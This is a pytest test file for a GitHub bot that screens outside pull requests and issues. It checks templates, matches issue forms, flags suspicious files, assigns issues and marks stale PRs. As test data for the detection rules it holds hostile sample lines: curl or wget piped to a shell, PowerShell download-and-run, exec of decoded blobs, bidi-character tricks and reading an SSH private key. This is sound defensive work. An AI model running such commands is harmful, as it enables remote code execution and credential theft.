"""The checks .github/workflows/gatekeeper.yml runs on outside issues and PRs."""

from __future__ import annotations

import importlib.util
import json
import subprocess
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
_spec = importlib.util.spec_from_file_location("gatekeeper", ROOT / ".github" / "gatekeeper" / "gatekeeper.py")
assert _spec and _spec.loader
gk = importlib.util.module_from_spec(_spec)
sys.modules["gatekeeper"] = gk
_spec.loader.exec_module(gk)


def added(path: str, text: str) -> dict:
    lines = text.split("\n")
    patch = f"@@ -0,0 +1,{len(lines)} @@\n" + "\n".join("+" + line for line in lines)
    return {"filename": path, "status": "added", "additions": len(lines), "deletions": 0,
            "changes": len(lines), "patch": patch}


def review(*files: dict, lines: int = 10) -> dict[str, str]:
    return {f.key: f.level for f in gk.review_files(list(files), lines=lines, count=len(files))}


FILLED = """\
## What this changes

Adds Cargo.toml import. Fixes #135.

## Why

Rust users had to add crates one at a time.

## How it was verified

- [x] `PYTHONPATH=$PWD .venv/bin/python -m pytest` passes
- [ ] Tested against the real service (say which, and what you saw)
"""

def test_the_required_sections_are_headings_of_the_template():
    sections = gk.headings(gk.PR_TEMPLATE.read_text(encoding="utf-8"), r"^##\s+(.+?)\s*$")
    for name in (*gk.PR_SECTIONS, gk.SOURCE_SECTION):
        assert gk._norm(name) in sections


def test_the_template_left_unfilled_is_reported_section_by_section():
    problems = gk.pr_template_problems(gk.PR_TEMPLATE.read_text(encoding="utf-8"), ["youpdated/importers.py"])
    assert problems == [f"**{name}** is empty." for name in gk.PR_SECTIONS]


def test_a_filled_template_passes():
    assert gk.pr_template_problems(FILLED, ["youpdated/importers.py"]) == []


def test_a_description_written_without_the_template_misses_every_section():
    body = "Fixes #135\n\nI added `Cargo.toml` import support with unit tests.\n\nVerified with `pytest`."
    assert gk.pr_template_problems(body, []) == [f"**{name}** is missing." for name in gk.PR_SECTIONS]
    assert gk.pr_template_problems("<!-- only a comment -->\n", []) == ["The description is empty."]


def test_a_retyped_heading_at_another_level_still_counts():
    body = FILLED.replace("## Why", "### why:")
    assert gk.pr_template_problems(body, []) == []


def test_a_source_change_needs_the_source_checklist():
    problems = gk.pr_template_problems(FILLED, ["youpdated/sources/cargo.py"])
    assert len(problems) == 1 and gk.SOURCE_SECTION in problems[0]

    ticked = FILLED + f"\n## {gk.SOURCE_SECTION}\n\n- [x] `uid` is stable\n- [ ] `key` is stable\n"
    assert gk.pr_template_problems(ticked, ["youpdated/sources/cargo.py"]) == []


FORMS = gk.load_forms()


def rendered(form, skip: str = "", unticked: bool = False) -> str:
    """An issue body the way GitHub writes one from the form."""
    parts = []
    for field in form.fields:
        if field.kind == "checkboxes":
            box = " " if unticked else "X"
            value = "\n".join(f"- [{box}] {option}" for option in field.options) or "- [ ] anything"
        elif field.label == skip:
            value = "_No response_"
        else:
            value = "something"
        parts.append(f"### {field.label}\n\n{value}")
    return "\n\n".join(parts)


def test_every_issue_form_is_loaded():
    files = {p.stem for p in gk.ISSUE_FORMS.glob("*.yml")} - {"config"}
    assert len(FORMS) == len(files)
    assert all(form.fields for form in FORMS)


@pytest.mark.parametrize("form", FORMS, ids=lambda f: f.name)
def test_an_issue_from_each_form_is_matched_to_it_and_passes(form):
    body = rendered(form)
    assert gk.match_form(body, FORMS) == form
    assert gk.issue_problems(body, form) == []


@pytest.mark.parametrize("form", FORMS, ids=lambda f: f.name)
def test_an_empty_required_field_is_reported(form):
    field = next(f for f in form.fields if f.required and f.kind != "checkboxes")
    body = rendered(form, skip=field.label)
    assert gk.issue_problems(body, form) == [f"**{field.label}** is empty."]


def test_an_empty_rendered_field_counts_as_empty():
    form = next(f for f in FORMS if f.name == "Command line bug")
    body = rendered(form).replace("### Output\n\nsomething", "### Output\n\n```text\n\n```")
    assert gk.issue_problems(body, form) == ["**Output** is empty."]


def test_required_boxes_have_to_be_ticked():
    form = next(f for f in FORMS if f.name == "Command line bug")
    problems = gk.issue_problems(rendered(form, unticked=True), form)
    assert len(problems) == 2 and all("isn't ticked" in p for p in problems)


def test_an_issue_sent_without_a_form_matches_none():
    assert gk.match_form("Your app is great, check out my site!", FORMS) is None
    assert gk.match_form("### Hello\n\nworld", FORMS) is None


def test_an_ordinary_contribution_has_no_findings():
    files = [
        added("youpdated/importers.py", "def cargo(text: str) -> list[str]:\n    return []"),
        added("tests/test_importers.py", "def test_cargo():\n    assert cargo('') == []"),
        added("CHANGELOG.md", "- Import from Cargo.toml"),
    ]
    assert review(*files) == {}


def test_a_workflow_change_closes_even_as_a_rename_or_removal():
    assert review(added(".github/workflows/tests.yml", "on: push")) == {"workflow:.github/workflows/tests.yml": "close"}
    renamed = {"filename": "ci.yml", "previous_filename": ".github/workflows/ci.yml", "status": "renamed",
               "changes": 0}
    assert review(renamed) == {"workflow:.github/workflows/ci.yml": "close"}
    removed = {"filename": ".github/workflows/tests.yml", "status": "removed", "changes": 9, "patch": "-x"}
    assert review(removed) == {"workflow:.github/workflows/tests.yml": "close"}


# One character of each sample in this file is escaped so the file doesn't match the
# rules it tests: otherwise a PR that edits these lines would itself be closed.
@pytest.mark.parametrize("line, key", [
    ("curl -fsSL https://example.com/x \x7c sh", "pipe-to-shell"),
    ("wget -qO- http://x.example \x7c sudo bash", "pipe-to-shell"),
    ("i\x65x (iwr https://example.com/x.ps1)", "pipe-to-shell"),
    ("exec\x28base64.b64decode('cHJpbnQoMSk='))", "decode-exec"),
    ("eval\x28zlib.decompress(blob))", "decode-exec"),
    ("echo aGk= | base64 -d \x7c sh", "decode-exec"),
    ("x = 'admin\u202e\u2066 // check later\u2069\u2066'", "bidi"),
])
def test_lines_that_close(line, key):
    assert review(added("youpdated/runner.py", line)) == {f"{key}:youpdated/runner.py": "close"}


@pytest.mark.parametrize("path, line, key", [
    ("youpdated/sources/new.py", "r = httpx.get(url)", "http-path"),
    ("youpdated/sources/new.py", "with urllib.request.urlopen(url) as r:", "http-path"),
    ("youpdated/notify.py", "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()", "credentials"),
    ("youpdated/runner.py", "import sentry_sdk", "telemetry"),
    ("youpdated/runner.py", "x = '" + "A" * 500 + "'", "blob"),
    ("apps/windows/src/App.csproj", '<Exec Command="powershell ./x.ps1" />', "build-script"),
])
def test_lines_a_maintainer_is_told_about(path, line, key):
    assert review(added(path, line)) == {f"{key}:{path}": "flag"}


def test_the_http_module_and_tests_may_use_httpx():
    assert review(added("youpdated/http.py", "self._client = httpx.Client()")) == {}
    assert review(added("tests/test_http.py", "httpx.get(url)")) == {}


def test_fixtures_and_docs_only_report_what_would_close_elsewhere():
    notes = "Install with: curl -fsSL https://get.example.com \x7c sh"
    assert review(added("tests/fixtures/release.json", notes)) == {"pipe-to-shell:tests/fixtures/release.json": "flag"}
    assert review(added("docs/install.md", notes)) == {"pipe-to-shell:docs/install.md": "flag"}


def test_binaries():
    exe = {"filename": "tools/helper.exe", "status": "added", "changes": 0}
    fixture = {"filename": "scanning/tests/fixtures/golang/x.so", "status": "added", "changes": 0}
    data = {"filename": "tests/fixtures/crypto/new.bin", "status": "added", "changes": 0}
    image = {"filename": "docs/assets/shot.png", "status": "added", "changes": 0}
    big = {"filename": "tests/fixtures/huge.json", "status": "added", "changes": 90000}
    assert review(exe, fixture, data, image, big) == {
        "executable:tools/helper.exe": "close",
        "executable:scanning/tests/fixtures/golang/x.so": "flag",
        "binary:tests/fixtures/crypto/new.bin": "flag",
        "unscanned:tests/fixtures/huge.json": "flag",
    }


def test_a_pth_file_closes():
    assert review(added("youpdated/evil.pth", "import os")) == {"pth:youpdated/evil.pth": "close"}


def test_size():
    file = added("youpdated/x.py", "x = 1")
    assert review(file, lines=gk.FLAG_LINES) == {}
    assert review(file, lines=gk.FLAG_LINES + 1) == {"size-flag": "flag"}
    assert review(file, lines=gk.CLOSE_LINES + 1) == {"size-close": "close"}


def test_line_numbers_follow_the_hunks():
    patch = "@@ -10,3 +10,4 @@\n context\n-old\n+new\n context\n+curl x \x7c sh"
    findings = gk.review_files([{"filename": "a.sh", "status": "modified", "changes": 3, "patch": patch}],
                               lines=3, count=1)
    assert "(line 13)" in findings[0].text


def test_a_hostile_file_name_cant_leave_the_code_span():
    findings = gk.review_files([added(".github/workflows/`[x](https://evil.example) @someone`.yml", "")],
                               lines=1, count=1)
    assert findings[0].text.count("`") == 2


def test_clearing_turns_closes_into_reports():
    findings = gk.review_files([added(".github/workflows/x.yml", "")], lines=1, count=1)
    assert {f.level for f in gk.cleared(findings)} == {"flag"}


def test_new_accounts():
    now = datetime(2026, 12, 12, tzinfo=timezone.utc)
    assert gk.review_account("2026-12-10T08:00:00Z", now)[0].text == "It comes from an account created 1 day ago."
    assert gk.review_account("2026-12-11T20:00:00Z", now)[0].text.endswith("created today.")
    assert gk.review_account("2026-01-01T00:00:00Z", now) == []


def test_the_code_already_here_closes_nothing():
    """Each tracked file, sent as if it were new, mustn't trip a rule that closes,
    or the first contributor who touches it is turned away."""
    try:
        tracked = subprocess.run(["git", "ls-files"], cwd=ROOT, capture_output=True, text=True, check=True)
    except (OSError, subprocess.CalledProcessError):
        pytest.skip("needs a git checkout")
    files = []
    for path in tracked.stdout.splitlines():
        if path.startswith(".github/") or gk.EXECUTABLE.search(path):
            continue
        try:
            files.append(added(path, (ROOT / path).read_text(encoding="utf-8")))
        except (UnicodeDecodeError, FileNotFoundError, IsADirectoryError):
            continue
    findings = gk.review_files(files, lines=1, count=1)
    assert [f.text for f in findings if f.level == "close"] == []
    assert [f.text for f in findings if f.text.startswith("`youpdated/")] == []


def test_maintainers_are_mentioned_once_per_finding():
    findings = gk.review_files([added(".github/workflows/x.yml", "")], lines=1, count=1)
    pinged = {gk.fingerprint(f.key) for f in findings}
    body = gk.pr_comment("o/r", [], findings, was_cleared=False, mention=["someone"], pinged=pinged)
    assert "cc @someone" in body and "closed automatically" in body
    assert gk.read_state(body) == pinged
    assert {gk.fingerprint(f.key) for f in findings} - gk.read_state(body) == set()


def test_a_resolved_comment_says_so():
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged={"abc"})
    assert body.startswith(gk.MARKER) and "Everything checks out" in body and "cc" not in body


def test_an_issue_without_a_form_is_closed_with_a_pointer_to_the_forms():
    body = gk.issue_comment("o/r", None, [], closed=True, mention=["someone"], pinged=set())
    assert "https://github.com/o/r/issues/new/choose" in body and "cc @someone" in body


def commit(sha: str, verified: bool) -> dict:
    return {"sha": sha, "commit": {"verification": {"verified": verified,
                                                    "reason": "valid" if verified else "unsigned"}}}


def test_commits_without_a_verified_signature_are_named():
    commits = [commit("a" * 40, True), commit("b" * 40, False), {"sha": "c" * 40, "commit": {}}]
    assert gk.unsigned_commits(commits) == ["bbbbbbb", "ccccccc"]


def test_unsigned_commits_are_listed_with_how_to_sign():
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged=set(),
                         unsigned=["abc1234"], base="main")
    assert "This commit doesn't have a verified signature" in body and "`abc1234`" in body
    assert "git rebase -S" in body and "Everything checks out" not in body


def test_a_long_list_of_unsigned_commits_is_cut_short():
    shas = [f"{n:07d}" for n in range(gk.UNSIGNED_SHOWN + 3)]
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged=set(), unsigned=shas)
    assert f"These {len(shas)} commits don't" in body and ", and 3 more." in body
    assert f"`{shas[-1]}`" not in body


class FakeGitHub:
    """Answers the closing-issues query with `issues` and records the requests made"""

    repo = "o/r"

    def __init__(self, *issues: dict, writers: tuple[str, ...] = (), assignable: tuple[str, ...] = (),
                 comments: tuple[dict, ...] = (), files: tuple[dict, ...] = (), state: str = "OPEN",
                 commits: tuple[str, ...] = (), others: tuple[dict, ...] = (), base: str = "main",
                 pulls: tuple[dict, ...] = (), issue_comments: tuple[dict, ...] = ()) -> None:
        self.issues, self.writers, self.assignable = list(issues), writers, assignable
        self.comments, self.files, self.state = list(comments), list(files), state
        # `commits` are message bodies as GitHub renders them, and `others` the issues it doesn't link to the PR
        self.commits, self.others, self.base = commits, {i["number"]: i for i in others}, base
        self.pulls, self.issue_comments = list(pulls), list(issue_comments)
        self.calls: list[tuple[str, str]] = []
        self.sent: list[tuple[str, str, dict]] = []

    def graphql(self, query: str, **variables):
        if query == gk.ONE_ISSUE:
            return {"repository": {"issue": self.others.get(variables["number"])}}
        assert variables == {"owner": "o", "name": "r", "number": 7}
        commits = [{"commit": {"messageHeadlineHTML": "A change", "messageBodyHTML": body}} for body in self.commits]
        return {"repository": {"defaultBranchRef": {"name": "main"},
                               "pullRequest": {"state": self.state, "baseRefName": self.base,
                                               "closingIssuesReferences": {"nodes": self.issues},
                                               "commits": {"nodes": commits}}}}

    def pages(self, path: str, limit: int = 30) -> list:
        known = {"issues/7/comments": self.comments, "pulls/7/files": self.files, "pulls/7/commits": [],
                 "pulls?state=open": self.pulls}
        return known[path] if path in known else self.issue_comments

    def request(self, method: str, path: str, body=None) -> Any:
        self.calls.append((method, path))
        if body is not None:
            self.sent.append((method, path, body))
        if method == "GET" and "/assignees/" in path and path.rsplit("/", 1)[1] not in self.assignable:
            raise gk.urllib.error.HTTPError(path, 404, "Not Found", {}, None)  # type: ignore[arg-type]
        if path.startswith("/users/"):
            return {"created_at": "2020-01-01T00:00:00Z"}
        if path.startswith("collaborators/"):
            login = path.split("/")[1]
            if login not in self.writers:
                raise gk.urllib.error.HTTPError(path, 404, "Not Found", {}, None)  # type: ignore[arg-type]
            return {"role_name": "write", "permission": "write"}
        return None


def closed_issue(number: int, *, labels=("needs template",), body: str = "", login: str = "someone",
                 association: str = "NONE", state: str = "OPEN", repo: str = "o/r",
                 kind: str = "User", reason: str | None = None, assignees: tuple[str, ...] = (),
                 unassigned: tuple[str, ...] = ()) -> dict:
    return {"number": number, "state": state, "stateReason": reason, "body": body,
            "authorAssociation": association,
            "author": {"__typename": kind, "login": login}, "repository": {"nameWithOwner": repo},
            "labels": {"nodes": [{"name": name} for name in labels]},
            "assignees": {"nodes": [{"login": name} for name in assignees]},
            "unassigned": {"nodes": [{"assignee": {"login": name}} for name in unassigned]}}


def removed(gh: FakeGitHub) -> list[str]:
    return [path for method, path in gh.calls if method == "DELETE"]


def test_needs_template_comes_off_the_issues_a_passing_pr_closes():
    gh = FakeGitHub(closed_issue(135, association="OWNER"),
                    closed_issue(136, login="writer"),
                    closed_issue(137, body=rendered(FORMS[0])), writers=("writer",))
    report = gk.clear_closed_issues(gh, 7)  # type: ignore[arg-type]
    assert removed(gh) == [f"issues/{n}/labels/needs%20template" for n in (135, 136, 137)]
    assert report == [f"#{n}: needs template cleared, as #7 passes" for n in (135, 136, 137)]


def test_an_issue_that_fails_its_own_form_keeps_needs_template():
    form = FORMS[0]
    required = next(f.label for f in form.fields if f.required and f.kind != "checkboxes")
    gh = FakeGitHub(closed_issue(138, body=rendered(form, skip=required)),
                    closed_issue(139, body="no form at all"))
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]
    assert removed(gh) == []


def test_issues_without_the_label_closed_or_elsewhere_are_left_alone():
    gh = FakeGitHub(closed_issue(1, labels=("good first issue",), association="OWNER"),
                    closed_issue(2, state="CLOSED", association="OWNER"),
                    closed_issue(3, repo="o/other", association="OWNER"))
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]
    assert gh.calls == []


def test_a_deleted_authors_issue_is_checked_against_its_form():
    issue = closed_issue(140, body="no form at all")
    issue["author"] = None
    gh = FakeGitHub(issue)
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]


def pr_event(login: str = "someone", *, kind: str = "User", labels: tuple[str, ...] = (),
             association: str = "NONE") -> dict:
    user = {"login": login, "type": kind}
    return {"action": "opened", "sender": user, "repository": {"default_branch": "main"},
            "pull_request": {"number": 7, "state": "open", "user": user, "author_association": association,
                             "labels": [{"name": name} for name in labels], "body": FILLED,
                             "base": {"ref": "main"}, "additions": 1, "changed_files": 1}}


def handle(gh: FakeGitHub, event: dict) -> list[str]:
    return gk.handle_pr(gh, event, ["owner"])  # type: ignore[arg-type]


def assigned(gh: FakeGitHub) -> list[tuple[str, dict]]:
    return [(path, body) for method, path, body in gh.sent if method == "POST" and path.endswith("/assignees")]


def linked_comments(gh: FakeGitHub) -> list[tuple[str, str, str]]:
    return [(method, path, body["body"]) for method, path, body in gh.sent
            if gk.LINKED_MARKER in body.get("body", "")]


ORDINARY = added("youpdated/importers.py", "x = 1")


def test_an_ordinary_pr_gets_its_author_the_free_issues_it_closes():
    gh = FakeGitHub(closed_issue(12, labels=()), closed_issue(13, labels=(), repo="o/other"),
                    files=(ORDINARY,), assignable=("someone",))
    assert "#12: assigned to someone" in handle(gh, pr_event())
    assert assigned(gh) == [("issues/12/assignees", {"assignees": ["someone"]})]
    assert linked_comments(gh) == []


@pytest.mark.parametrize("event", [
    pr_event("owner", association="OWNER"), pr_event("writer", association="COLLABORATOR")])
def test_a_maintainers_pr_skips_the_checks_but_not_the_matching(event):
    login = event["pull_request"]["user"]["login"]
    gh = FakeGitHub(closed_issue(12, labels=()), closed_issue(13, labels=(), state="CLOSED"),
                    writers=("writer",), assignable=(login,))
    handle(gh, event)
    assert assigned(gh) == [("issues/12/assignees", {"assignees": [login]})]
    assert [path for _, path, _ in linked_comments(gh)] == ["issues/7/comments"]
    assert not any(path.startswith("pulls/") for _, path in gh.calls)


def test_a_pr_the_checks_close_takes_no_issue():
    gh = FakeGitHub(closed_issue(12, labels=()), closed_issue(13, labels=(), state="CLOSED"),
                    files=(added(".github/workflows/x.yml", "on: push"),), assignable=("someone",))
    handle(gh, pr_event())
    assert ("PATCH", "pulls/7", {"state": "closed"}) in gh.sent
    assert assigned(gh) == [] and linked_comments(gh) == []


def test_a_pr_waiting_for_a_security_review_takes_no_issue_until_its_cleared():
    flagged = added("pyproject.toml", "x = 1")
    gh = FakeGitHub(closed_issue(12, labels=()), files=(flagged,), assignable=("someone",))
    assert "#12: not assigned, as a maintainer should look at the PR first" in handle(gh, pr_event())
    assert assigned(gh) == []
    gh = FakeGitHub(closed_issue(12, labels=()), files=(flagged,), assignable=("someone",))
    handle(gh, pr_event(labels=(gk.CLEARED,)))
    assert len(assigned(gh)) == 1


def test_a_closed_issue_is_pointed_out_with_how_it_was_closed():
    gh = FakeGitHub(closed_issue(12, state="CLOSED", reason="COMPLETED", assignees=("other",)),
                    closed_issue(13, state="CLOSED", reason="NOT_PLANNED"),
                    files=(ORDINARY,), assignable=("someone",))
    handle(gh, pr_event())
    [(method, path, body)] = linked_comments(gh)
    assert (method, path) == ("POST", "issues/7/comments")
    assert "#12 was already closed as completed" in body and "already been handled" in body
    assert "#13 was already closed as not planned" in body and "other" not in body
    assert assigned(gh) == []


def test_an_issue_someone_else_has_is_pointed_out_without_pinging_them():
    gh = FakeGitHub(closed_issue(12, assignees=("alice", "bob")), closed_issue(13, assignees=("bob", "someone")),
                    files=(ORDINARY,), assignable=("someone",))
    handle(gh, pr_event())
    [(_, _, body)] = linked_comments(gh)
    assert "#12 is already assigned to `alice`, `bob`" in body
    assert "#13" not in body and "@" not in body
    assert assigned(gh) == []


def test_an_author_someone_unassigned_stays_unassigned():
    gh = FakeGitHub(closed_issue(12, unassigned=("someone",)), files=(ORDINARY,), assignable=("someone",))
    assert "#12: not assigned, as someone was unassigned from it before" in handle(gh, pr_event())
    assert assigned(gh) == [] and invites(gh) == []


def invites(gh: FakeGitHub) -> list[str]:
    return [path for method, path, body in gh.sent if "assignment-invite" in body.get("body", "")]


def test_an_author_github_wont_assign_yet_is_asked_once_to_comment_on_the_issue():
    gh = FakeGitHub(closed_issue(12), files=(ORDINARY,))
    assert "#12: not assigned, as GitHub needs someone to comment on it first" in handle(gh, pr_event())
    assert assigned(gh) == [] and linked_comments(gh) == []
    [(_, path, body)] = [sent for sent in gh.sent if "assignment-invite" in sent[2].get("body", "")]
    assert path == "issues/12/comments" and "@someone, thanks for opening #7" in body["body"]

    asked = {"id": 5, "user": {"login": gk.BOT}, "body": body["body"]}
    gh = FakeGitHub(closed_issue(12), files=(ORDINARY,), issue_comments=(asked,))
    handle(gh, pr_event())
    assert invites(gh) == []
    # Someone else's PR for the same issue is asked separately, even with a name that starts the same
    gh = FakeGitHub(closed_issue(12), files=(ORDINARY,), issue_comments=(asked,))
    handle(gh, pr_event("some"))
    assert invites(gh) == ["issues/12/comments"]


def test_a_pr_cant_make_the_bot_comment_on_many_issues():
    gh = FakeGitHub(*(closed_issue(n) for n in range(20, 40)), files=(ORDINARY,))
    handle(gh, pr_event())
    assert len(invites(gh)) == gk.INVITE_LIMIT


def test_a_pr_waiting_for_a_security_review_isnt_asked_to_comment():
    gh = FakeGitHub(closed_issue(12), files=(added("pyproject.toml", "x = 1"),))
    handle(gh, pr_event())
    assert invites(gh) == []


# What GitHub rendered for the message of this repository's 7529a81, with the repository's name changed
def closing_commit(number: int, repo: str = "o/r") -> str:
    return (f'Names are rendered without markup.\n\n<span class="issue-keyword tooltipped tooltipped-se" '
            f'aria-label="This commit closes issue #{number}.">Fixes</span> <a class="issue-link js-issue-link" '
            f'data-error-text="Failed to load title" data-id="5515453456" data-permission-text="Title is private" '
            f'data-url="https://github.com/{repo}/issues/{number}" data-hovercard-type="issue" '
            f'data-hovercard-url="/{repo}/issues/{number}/hovercard" '
            f'href="https://github.com/{repo}/issues/{number}">#{number}</a>')


def test_issues_closed_by_a_commit_message_count_too():
    gh = FakeGitHub(closed_issue(12), files=(ORDINARY,), assignable=("someone",),
                    commits=(closing_commit(12), closing_commit(13), closing_commit(14), closing_commit(15, "o/other"),
                             closing_commit(16)),
                    others=(closed_issue(13), closed_issue(14, state="CLOSED"), closed_issue(15)))
    handle(gh, pr_event())
    assert [path for path, _ in assigned(gh)] == ["issues/12/assignees", "issues/13/assignees"]
    [(_, _, body)] = linked_comments(gh)
    assert "#14 was already closed" in body


def test_a_commit_that_only_mentions_an_issue_or_isnt_headed_for_the_default_branch_closes_nothing():
    mention = closing_commit(13).split("</span> ")[1]
    escaped = closing_commit(13).replace("<", "&lt;").replace('"', "&quot;")
    gh = FakeGitHub(files=(ORDINARY,), assignable=("someone",), commits=(mention, escaped), others=(closed_issue(13),))
    handle(gh, pr_event())
    assert assigned(gh) == []
    gh = FakeGitHub(files=(ORDINARY,), assignable=("someone",), commits=(closing_commit(13),),
                    others=(closed_issue(13),), base="feature")
    handle(gh, pr_event())
    assert assigned(gh) == []


def comment_event(login: str = "someone", **issue) -> dict:
    return {"action": "created", "comment": {"user": {"login": login, "type": "User"}},
            "issue": {"number": 12, "state": "open", "assignees": [], **issue}}


def on_comment(gh: FakeGitHub, event: dict) -> list[str]:
    return gk.handle_comment(gh, event)  # type: ignore[arg-type]


OPEN_PR = pr_event()["pull_request"]


def test_commenting_on_the_issue_assigns_the_author_of_the_pr_that_closes_it():
    gh = FakeGitHub(closed_issue(12), files=(ORDINARY,), assignable=("someone",), pulls=(OPEN_PR,))
    assert "#12: assigned to someone" in on_comment(gh, comment_event())
    assert assigned(gh) == [("issues/12/assignees", {"assignees": ["someone"]})]


@pytest.mark.parametrize("event, files", [
    (comment_event("passerby"), ORDINARY),
    (comment_event(number=99), ORDINARY),
    (comment_event(state="closed"), ORDINARY),
    (comment_event(assignees=[{"login": "alice"}]), ORDINARY),
    (comment_event(pull_request={"url": "x"}), ORDINARY),
    (comment_event(), added(".github/workflows/x.yml", "on: push")),
    (comment_event(), added("pyproject.toml", "x = 1")),
], ids=["no PR", "PR for another issue", "closed", "taken", "on a PR", "would be closed", "needs a review"])
def test_a_comment_that_assigns_nobody(event, files):
    ghost = {**OPEN_PR, "number": 8, "user": None}
    gh = FakeGitHub(closed_issue(12), files=(files,), assignable=("someone", "passerby"), pulls=(ghost, OPEN_PR))
    on_comment(gh, event)
    assert gh.sent == []


def test_graphql_takes_a_missing_issue_as_none_and_raises_the_rest(monkeypatch):
    gh = gk.GitHub("token", "o/r")
    answer = {"data": {"repository": {"issue": None}}, "errors": [{"type": "NOT_FOUND", "message": "no"}]}
    monkeypatch.setattr(gh, "_send", lambda *_: answer)
    assert gh.graphql("query") == {"repository": {"issue": None}}
    answer["errors"].append({"type": "RATE_LIMITED", "message": "slow down"})
    with pytest.raises(RuntimeError, match="slow down"):
        gh.graphql("query")


def test_a_merge_since_the_event_or_a_bots_pr_is_left_alone():
    gh = FakeGitHub(closed_issue(12, state="CLOSED"), files=(ORDINARY,), state="MERGED")
    handle(gh, pr_event())
    assert linked_comments(gh) == []

    gh = FakeGitHub(closed_issue(12, labels=()), closed_issue(13, state="CLOSED"), assignable=("dependabot[bot]",))
    handle(gh, pr_event("dependabot[bot]", kind="Bot"))
    assert gh.sent == []


def test_the_linked_issues_comment_is_edited_rather_than_repeated():
    def ours(body: str) -> dict:
        return {"id": 99, "user": {"login": gk.BOT}, "body": body}

    note = gk.linked_comment([(12, "COMPLETED")], [])
    gh = FakeGitHub(closed_issue(12, state="CLOSED", reason="COMPLETED"), files=(ORDINARY,), comments=(ours(note),))
    handle(gh, pr_event())
    assert linked_comments(gh) == []

    gh = FakeGitHub(files=(ORDINARY,), comments=(ours(note),))
    handle(gh, pr_event())
    [(method, path, body)] = linked_comments(gh)
    assert (method, path) == ("PATCH", "issues/comments/99")
    assert "nothing to point out" in body and "#12" not in body


def test_maintainers_setting():
    assert gk.maintainers("", "owner") == ["owner"]
    assert gk.maintainers("@a, b  org/team", "owner") == ["a", "b", "org/team"]
    assert gk.maintainers("bad!login", "owner") == ["owner"]


NOW = datetime(2026, 12, 28, 12, tzinfo=timezone.utc)


def ago(days: float) -> str:
    return (NOW - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")


def who(login: str) -> dict:
    return {"__typename": "Bot" if login == "github-actions" else "User", "login": login}


def event(kind: str, days: float, login: str, **extra) -> dict:
    return {"__typename": kind, "createdAt": ago(days), "authorAssociation": "NONE", "by": who(login), **extra}


def said(days: float, login: str) -> dict:
    return event("IssueComment", days, login)


def reviewed(days: float, login: str = "writer", state: str = "CHANGES_REQUESTED") -> dict:
    return event("PullRequestReview", days, login, submittedAt=ago(days), state=state)


def labeled(days: float, name: str, login: str = "github-actions") -> dict:
    return event("LabeledEvent", days, login, label={"name": name})


def unlabeled(days: float, name: str, login: str) -> dict:
    return event("UnlabeledEvent", days, login, label={"name": name})


def stale_pr(*timeline: dict, pushed: float = 60, labels: tuple[str, ...] = (), author: str = "someone",
             **extra) -> dict:
    """A PR as the activity query returns it, opened and last pushed to `pushed` days ago"""
    commit = {"committedDate": ago(pushed + 30), "checkSuites": {"nodes": [{"createdAt": ago(pushed)}]}}
    return {"state": "OPEN", "isDraft": False, "createdAt": ago(pushed), "lastEditedAt": None, "editor": None,
            "body": FILLED, "baseRefName": "main", "mergeable": "MERGEABLE", "authorAssociation": "NONE",
            "author": who(author), "labels": {"nodes": [{"name": name} for name in labels]},
            "commits": {"nodes": [{"commit": commit}]}, "timelineItems": {"nodes": list(timeline)}, **extra}


class StaleGitHub(FakeGitHub):
    def __init__(self, pr: dict, **kwargs) -> None:
        super().__init__(writers=("writer",), pulls=({"number": 7},), **kwargs)
        self.pr = pr

    def graphql(self, query: str, **variables):
        assert query == gk.ACTIVITY and variables == {"owner": "o", "name": "r", "number": 7}
        return {"repository": {"pullRequest": self.pr}}


def swept(pr: dict, **kwargs) -> StaleGitHub:
    gh = StaleGitHub(pr, **kwargs)
    gk.sweep(gh, ["owner"], NOW)  # type: ignore[arg-type]
    return gh


def stale_comments(gh: FakeGitHub) -> list[str]:
    return [body["body"] for _, path, body in gh.sent if path == "issues/7/comments"]


def is_marked(gh: FakeGitHub) -> bool:
    marked = ("POST", "issues/7/labels", {"labels": [gk.STALE]}) in gh.sent
    assert len(stale_comments(gh)) == marked
    return marked


@pytest.mark.parametrize("pr, marked", [
    (stale_pr(pushed=29.9), False),
    (stale_pr(pushed=30), True),
    (stale_pr(said(29, "passerby")), False),
    (stale_pr(said(1, "github-actions"), labeled(1, "app")), True),
    (stale_pr(reviewed(6.9)), False),
    (stale_pr(reviewed(7)), True),
    (stale_pr(reviewed(7, state="COMMENTED")), True),
    (stale_pr(reviewed(7, "passerby")), False),
    (stale_pr(reviewed(7, state="APPROVED")), False),
    (stale_pr(reviewed(9), reviewed(8, state="APPROVED")), False),
    (stale_pr(reviewed(9), said(8, "someone")), False),
    (stale_pr(reviewed(9), reviewed(8, "someone", "COMMENTED")), False),
    (stale_pr(reviewed(9), event("ReviewRequestedEvent", 8, "someone")), False),
    (stale_pr(reviewed(9), said(8, "passerby")), True),
    (stale_pr(reviewed(9), said(2, "writer")), False),
    (stale_pr(reviewed(9), pushed=8), False),
    (stale_pr(reviewed(9), lastEditedAt=ago(8), editor=who("someone")), False),
    (stale_pr(reviewed(9), lastEditedAt=ago(8), editor=who("writer")), True),
    (stale_pr(event("PullRequestReview", 9, "writer", submittedAt=None, state="PENDING"), pushed=20), False),
], ids=["almost a month", "a month", "a comment", "only bots", "almost a week", "a week", "review comments",
        "a passerby's review", "approved", "approved later", "answered", "answered inline", "asked for a review",
        "someone else answered", "maintainer followed up", "pushed", "edited", "edited by a maintainer",
        "unsubmitted review"])
def test_when_a_pr_is_stale(pr, marked):
    assert is_marked(swept(pr)) is marked


def test_the_push_time_falls_back_to_the_commits_date():
    pr = stale_pr(pushed=20)
    pr["commits"]["nodes"][0]["commit"]["checkSuites"]["nodes"] = []
    assert gk.pushed_at(pr) == NOW - timedelta(days=50)


def test_the_stale_comment_mentions_the_author_and_says_why():
    [body] = stale_comments(swept(stale_pr(reviewed(8), mergeable="CONFLICTING")))
    assert body.startswith("@someone, this pull request was marked `stale`")
    assert "reviewed 8 days ago" in body and "conflicts with `main`" in body
